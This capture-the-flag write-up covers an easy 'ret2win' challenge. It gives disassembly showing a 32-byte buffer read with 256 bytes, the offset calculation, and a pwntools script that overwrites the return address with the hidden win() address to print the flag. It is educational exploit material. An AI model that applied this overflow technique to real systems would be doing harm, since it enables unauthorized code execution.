# ret2win

**Category:** Pwn
**Difficulty:** Easy
**Points:** 100
**Technique:** Return-to-win (ret2win) stack buffer overflow

## Challenge Description

A vulnerable Linux binary contains a hidden function that is never called during normal execution. A memory corruption vulnerability provides an opportunity to redirect execution flow into that function to recover the flag.

## Binary Info

```
File:   ret2win
Arch:   x86-64
Type:   ELF 64-bit LSB executable, dynamically linked, not stripped
```

### Protections (checksec)

| Protection | Status         |
|------------|----------------|
| RELRO      | Partial RELRO  |
| Canary     | None           |
| NX         | Enabled        |
| PIE        | Disabled       |

- **No stack canary** → a stack buffer overflow can overwrite the saved return address undetected.
- **No PIE** → all code addresses (including the hidden `win` function) are fixed and known ahead of time, no leak required.
- **NX enabled** → can't execute shellcode on the stack, but that's fine — we're redirecting execution to existing code (`win`), not injecting new code.

## Vulnerability

Disassembly of `main`:

```asm
0000000000401220 <main>:
  401220: push   rbp
  401221: mov    rbp,rsp
  401224: sub    rsp,0x20
  ...
  401234: lea    rax,[rbp-0x20]      ; buffer address (32 bytes)
  401238: mov    edx,0x100           ; size = 0x100 (256 bytes)
  40123d: mov    rsi,rax
  401240: mov    edi,0x0             ; fd = stdin
  401245: call   read@plt            ; read(0, buf, 256)
```

`main` allocates a 32-byte buffer on the stack (`rbp-0x20`) but calls `read()` with a size of `0x100` (256 bytes). This is a classic stack-based buffer overflow: user input can overwrite far past the buffer, through the saved RBP, and into the saved return address.

## The Hidden Function

```asm
0000000000401182 <win>:
  401182: push   rbp
  401183: mov    rbp,rsp
  401186: mov    esi,0x0
  40118b: lea    rdi,[rip+0xe72]     ; filename string
  401197: call   open@plt
  40119c: mov    ecx,0x100
  4011a1: mov    edx,0x0
  4011a6: mov    esi,eax
  4011a8: mov    edi,0x1             ; fd = stdout
  4011ad: call   sendfile@plt        ; sendfile(stdout, fd, NULL, 0x100)
  4011b3: pop    rbp
  4011b4: ret
```

`win()` is never called from `main` or anywhere else in normal control flow. It opens a file and uses `sendfile()` to write its contents to stdout — this is the function that prints the flag. It lives at a fixed address: **`0x401182`**.

## Exploit Plan

1. Compute the offset from the start of the buffer to the saved return address:
   - Buffer size: `0x20` (32 bytes)
   - Saved RBP: 8 bytes
   - **Total offset: 40 bytes**
2. Overflow the buffer with 40 bytes of padding, followed by the address of `win()` (`0x401182`) packed as a little-endian 8-byte value.
3. When `main` executes `leave; ret`, it pops our fake "return address" off the stack and jumps directly into `win()`, printing the flag.

### Payload Layout

```
[ 40 bytes of padding (fills buffer + saved RBP) ][ 8 bytes: win() address ]
```

## Exploit Script

```python
#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

exe = './ret2win'
e = ELF(exe)

HOST = '172.31.13.45'
PORT = 32448

win_addr = e.symbols['win']
log.info(f"win() @ {hex(win_addr)}")

# 40 bytes of padding to reach saved return address, then win() address
payload = b'A' * 40 + p64(win_addr)

io = remote(HOST, PORT)
banner = io.recvrepeat(1)
if banner:
    print(banner.decode(errors='replace'))

io.sendline(payload)
io.interactive()
```

## Running It

```bash
pip install pwntools
python3 exploit.py
```

## Result

```
Whats your name?
Hello AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x82\x11@ctf{ov3rwr!t!ng_r3turn_4dd355}
```

**Flag:** `ctf{ov3rwr!t!ng_r3turn_4dd355}`

## Key Takeaways

- Classic ret2win: no canary + no PIE + a hidden "win" function = direct return-address overwrite, no ASLR bypass or leak needed.
- The `\x82\x11@` bytes visible in the output are the little-endian encoding of `0x401182` (`82 11 40 00 00 00 00 00`), confirming the overwritten return address landed exactly on `win()`.
- Root cause: mismatched buffer size (`0x20`) vs. `read()` size (`0x100`) — always validate that input length is bounded by the destination buffer size.
